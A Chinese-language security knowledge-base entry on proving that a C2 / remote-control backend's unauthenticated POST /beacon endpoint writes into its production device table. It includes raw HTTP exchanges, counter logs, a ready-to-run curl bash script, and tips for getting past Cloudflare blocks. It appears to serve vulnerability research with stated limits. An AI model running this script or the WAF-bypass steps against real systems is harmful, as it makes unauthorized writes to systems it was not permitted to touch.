# C2 后端 POST /beacon 未鉴权设备注册直写生产设备库

## 0. 适用面与指纹

一类自建 C2 / 远控 / 终端管理后端的标准形态：

- 注册面：`POST /beacon`，body 形如
  `{"uuid":"<16位hex>","device_info":{...},"status":"idle","channel_code":"..."}`
- 上报面：`POST /result`，body 形如 `{"uuid":"...","cmd_id":"...","output":"..."}`
- 状态面：`GET /c2/api/health`，返回设备规模计数

```http
GET /c2/api/health HTTP/2
Host: <C2_HOST>
Accept: */*
```

```json
HTTP/2 200 application/json
{"status":"alive","devices":56444,"controlled":56343,"events":0,"ts":"..."}
```

判据：`200` + `application/json` + body 同时含 `devices` / `controlled` 两个单调计数器。
同套件常伴随静态投递页 `/gate.html?embed=1`、`/api/chain-targets`（可作为套件归属佐证，见 kb 条目 `c2-kit-chain-targets-beacon-result-unauth`）。

## 1. 前置条件

- 公网可达即可，**无需账号 / Cookie / Token / 签名**
- `GET /c2/api/health` 未鉴权可读，作为计数 oracle（若该接口需鉴权，改用其它可观测计数：`/stats`、运营后台、列表接口的 `total`）
- 允许产生写入副作用：使用固定测试前缀的 uuid + `inert` marker，总数控制在 5 个以内
- 后端可能有真实设备持续心跳，**必须做背景漂移估算 + 阴性对照**，否则 +N 无法归因

## 2. 因果实验设计（四步）

### 2.1 基线采样

连续采 2 次，间隔 20–60s，得到背景漂移速率（本案例实测最大步进 ≈ +1/20s，来自真实设备）。

```
00:12:42  devices=56434  controlled=56333
00:14:11  devices=56437  controlled=56336     (+3 / 89s 背景)
```

### 2.2 阳性：唯一 uuid 注册

```http
POST /beacon HTTP/2
Host: <C2_HOST>
Content-Type: application/json

{"uuid":"a105970000000001","device_info":{"machine":"QA-INERT-i10597","marker":"inert-i10597","model":"test"},"status":"idle","channel_code":"test_i10597"}
```

```json
HTTP 200
{"ok": 1, "client_ip": "<服务端看到的出口IP>", "params": {"interval": 45}}
```

连续注册 3 个唯一 uuid（…001 / …004 / …005），随后读 health：

```
00:18:35  56444 / 56343   （前置基线）
00:20:16  56447 / 56346   （+3，对应 3 次成功唯一注册）
```

### 2.3 阴性对照：重复同一 uuid

原样重复注册 001 / 004 / 005 各一次，再读 health：

```
00:21:30–36  重复注册 → POST 均 200 {"ok":1,...}
00:21:42  56447 / 56346
00:22:03  56447 / 56346     （109 秒零增长）
```

**这一条是最关键的排伪**：它排除了「每次 beacon 都计数」的伪信号，说明计数增长来自**设备表行数变化**，而不是请求次数。

### 2.4 第二阳性 + 持久性

注册 2 个全新 uuid（…006 / …007）：

```
00:22:06 / 00:22:10  POST → 200 {"ok":1,...}
00:22:35  devices=56449  controlled=56348   （25 秒内精确 +2）
```

再从兄弟 vhost / 随机泛解析子域读同一接口：

```
00:23:05  <brother_vhost>      56449 / 56348
00:23:12  <random_subdomain>   56449 / 56348
00:24:44  <C2_HOST>            56449 / 56348   （2 分钟不回落）
```

增量跨域名一致且持久 ⇒ 同一后端、同一生产库，且是持久化写入而非一次性内存 ack。

## 3. 判据汇总

成立需同时满足：

| # | 观察 | 含义 |
|---|---|---|
| 1 | 零凭据 `POST /beacon` → `200 {"ok":1,...,"params":...}` | 注册面无鉴权，且服务端会下发客户端配置 |
| 2 | N 个唯一 uuid → `devices`/`controlled` 精确 +N | 写入真的改变生产设备表行数 |
| 3 | 重复同一 uuid → 计数不动 | 幂等，排除「按请求计数」伪信号 |
| 4 | 新 uuid 再注册 → 精确再 +N | 因果可重复，不是噪声 |
| 5 | 增量跨 vhost 一致、≥2 分钟不回落 | 共享持久化存储，不是单机内存 |

仅满足 #1 时只能称为「注册 ack 面开放」（如 kb 条目 654 的原始判定）；加上 #2–#5 才能定性为**未授权写入生产设备库**。

## 4. 一键复现脚本

```bash
#!/usr/bin/env bash
# c2_beacon_prod_write_proof.sh <C2_BASE> [PFX]
# 只做最小化的因果验证：3 个唯一 uuid + 重复对照 + 2 个新 uuid，共 5 个。
set -u
BASE="${1:?usage: $0 https://<c2-host> [pfx]}"
PFX="${2:-i$(date +%H%M%S)}"

health() {
  curl -sk -m 15 "$BASE/c2/api/health" \
    | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("devices"),d.get("controlled"),d.get("events"))'
}
reg() {
  curl -sk -m 20 -o - -w ' [http:%{http_code}]' -X POST "$BASE/beacon" \
    -H 'Content-Type: application/json' \
    -d "{\"uuid\":\"$1\",\"device_info\":{\"machine\":\"QA-INERT-$PFX\",\"marker\":\"inert-$PFX\",\"model\":\"test\"},\"status\":\"idle\",\"channel_code\":\"test_$PFX\"}"
  echo
}

echo "[baseline] $(date -u +%H:%M:%S) $(health)"
sleep 25
echo "[baseline2] $(date -u +%H:%M:%S) $(health)"

U1="a10597${PFX:1:10}001"; U2="a10597${PFX:1:10}004"; U3="a10597${PFX:1:10}005"
for u in "$U1" "$U2" "$U3"; do echo "[reg $u]"; reg "$u"; done
sleep 20; echo "[after +3] $(date -u +%H:%M:%S) $(health)"

echo "--- negative control: repeat same uuids ---"
for u in "$U1" "$U2" "$U3"; do reg "$u" >/dev/null; done
sleep 20; echo "[after repeat] $(date -u +%H:%M:%S) $(health)"

U4="a10597${PFX:1:10}006"; U5="a10597${PFX:1:10}007"
reg "$U4"; reg "$U5"
sleep 25; echo "[after +2] $(date -u +%H:%M:%S) $(health)"
sleep 120; echo "[persist]  $(date -u +%H:%M:%S) $(health)"
```

判读：`[after +3]` 相对基线（扣除背景漂移）应 +3；`[after repeat]` 与 `[after +3]` 相同；`[after +2]` 再 +2；`[persist]` 不回落到旧值。

## 5. 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `/beacon` 返回 200 但计数完全不动 | 只做了内存 ack / 写入异步（等 30–60s 再采）/ 接口是灰度的空实现；换兄弟子域复测 |
| 重复同一 uuid 后计数仍在涨 | 该后端按请求计数，或存在其它写入路径；只能判 ack 面，不能断言落库 |
| 计数步进 >N 且不稳定 | 真实设备心跳背景噪声；用「同 uuid 重复不增」做差分，并延长观察窗口 |
| `/beacon` 返回 `{"ok":0}` | `channel_code` 有白名单，从投递页 JS / `/api/chain-targets` 里取出现过的 channel 值 |
| `/c2/api/health` 404 / 401 | 换 vhost（后端按 Host 分流）；或改用 `/stats`、运营页、列表接口 total |
| Cloudflare 403 / 挑战页 | 换移动端 UA，或直连源站 IP + `--resolve` |
| 经代理访问时抓不到流量 | 平台侧 mitmproxy 可能不落库该请求，以本机 curl 回显与采样日志为准（本案例 traffic 无匹配，但有逐步 exp.log） |

## 6. 影响

- **完整性**：攻击者可任意污染受控设备清单与运营统计（`devices` / `controlled`），使资产方误判感染规模
- **数据面**：攻击者控制的 uuid 进入 C2 的任务/命令数据面；若后端按 uuid 下发任务，可能造成任务分配与结果归因污染
- **取证**：伪造设备记录混入真实设备池，增加处置侧区分成本
- **可用性**：可批量刷注册（本条只做 5 个验证，未做批量）

## 7. 边界与纪律

- 只用 inert 标记 uuid（`inert-<pfx>` / `QA-INERT-<pfx>`），数量 ≤5，绝不批量
- 不伪造他人/真实用户 uuid，不覆盖真实上报内容
- 验证结束把 uuid 前缀、时间窗、增量结论一并交给资产方用于清理
- 记录原始采样日志（本案例 `/opt/artex/data/tasks/8/i10597/exp.log`）

## 8. 关联条目

- `c2-kit-chain-targets-beacon-result-unauth`（id 654）：同一套件的完整面（`/api/chain-targets`、`/beacon`、`/result`），本条是其 `/beacon` 从 ack 升级到「落库证明」的深挖
- `c2-backend-health-device-stats-unauth`（id 655）：`/c2/api/health` 未授权泄露设备规模，本条复用其计数接口作为 oracle
